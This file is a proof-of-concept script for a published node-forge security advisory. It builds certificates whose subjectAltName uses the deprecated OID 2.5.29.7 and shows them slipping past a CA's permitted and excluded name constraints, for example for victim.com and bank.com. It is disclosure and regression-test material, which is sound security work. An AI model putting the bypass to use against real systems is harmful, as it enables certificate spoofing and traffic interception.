// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-3749-gxg9-4qm7
//
// @ceeditnetwork
//
// Regression tests: tests/unit/x509.js ("should check names in the deprecated
// subjectAltName extension").
//
// Run: node tests/pocs/ghsa-3749-gxg9-4qm7.js

// poc.js  —  node poc.js /path/to/forge
const forge = require('../..');
const pki = forge.pki;
const asn1 = forge.asn1;

const keys = pki.rsa.generateKeyPair(2048);

function issue({subject, issuer, ca, extensions}) {
  const c = pki.createCertificate();
  c.publicKey = keys.publicKey;
  c.serialNumber = '0' + Math.floor(Math.random() * 1e6);
  c.validity.notBefore = new Date(Date.now() - 60000);
  c.validity.notAfter = new Date(Date.now() + 365 * 864e5);
  c.setSubject(subject);
  c.setIssuer(issuer);
  const exts = (extensions || []).slice();
  if(ca) {
    exts.push({name: 'basicConstraints', cA: true},
      {name: 'keyUsage', keyCertSign: true, cRLSign: true});
  }
  c.setExtensions(exts);
  c.sign(keys.privateKey, forge.md.sha256.create());
  return pki.certificateFromPem(pki.certificateToPem(c)); // round-trip like a real peer cert
}

function nameConstraints(permitted, excluded) {
  const subtrees = (tag, list) => asn1.create(asn1.Class.CONTEXT_SPECIFIC,
    tag, true, list.map(v => asn1.create(asn1.Class.UNIVERSAL,
      asn1.Type.SEQUENCE, true,
      [asn1.create(asn1.Class.CONTEXT_SPECIFIC, 2, false, v)])));
  const seq = [];
  if(permitted.length) seq.push(subtrees(0, permitted));
  if(excluded.length) seq.push(subtrees(1, excluded));
  return {id: '2.5.29.30', critical: true,
    value: asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, seq)};
}

const dn = cn => [{name: 'commonName', value: cn}];
const root = issue({subject: dn('Root'), issuer: dn('Root'), ca: true});
const caStore = pki.createCaStore([root]);

function run(label, caNc, leafExts, leafCn) {
  const ca = issue({subject: dn('Constrained CA'), issuer: dn('Root'),
    ca: true, extensions: [caNc]});
  const leaf = issue({subject: dn(leafCn), issuer: dn('Constrained CA'),
    extensions: leafExts});
  let result;
  try { result = pki.verifyCertificateChain(caStore, [leaf, ca]); }
  catch(e) { result = 'REJECTED (' + e.message + ')'; }
  const san = leaf.getExtension('subjectAltName');
  console.log('\n[' + label + ']');
  console.log('  verifyCertificateChain():', result);
  console.log('  getExtension("subjectAltName") -> id', san && san.id,
    'names', san && san.altNames.map(a => a.value));
  return result === true;
}

const permitExample = nameConstraints(['.example.com'], []);
const excludeBank   = nameConstraints([], ['bank.com']);

// control: genuine OID is correctly rejected
run('control: 2.5.29.17 SAN victim.com, CA permits .example.com', permitExample,
  [{name: 'subjectAltName', altNames: [{type: 2, value: 'victim.com'}]}], 'www.example.com');
// A: deprecated-OID SAN only
run('A: only 2.5.29.7 SAN victim.com, CA permits .example.com', permitExample,
  [{id: '2.5.29.7', altNames: [{type: 2, value: 'victim.com'}]}], 'www.example.com');
// B: deprecated-OID SAN before a compliant SAN
run('B: 2.5.29.7 SAN victim.com before 2.5.29.17 SAN www.example.com', permitExample,
  [{id: '2.5.29.7', altNames: [{type: 2, value: 'victim.com'}]},
   {name: 'subjectAltName', altNames: [{type: 2, value: 'www.example.com'}]}], 'www.example.com');
// C: excluded subtree bypass
run('C: 2.5.29.7 SAN bank.com, CA excludes bank.com', excludeBank,
  [{id: '2.5.29.7', altNames: [{type: 2, value: 'bank.com'}]}], 'leaf');
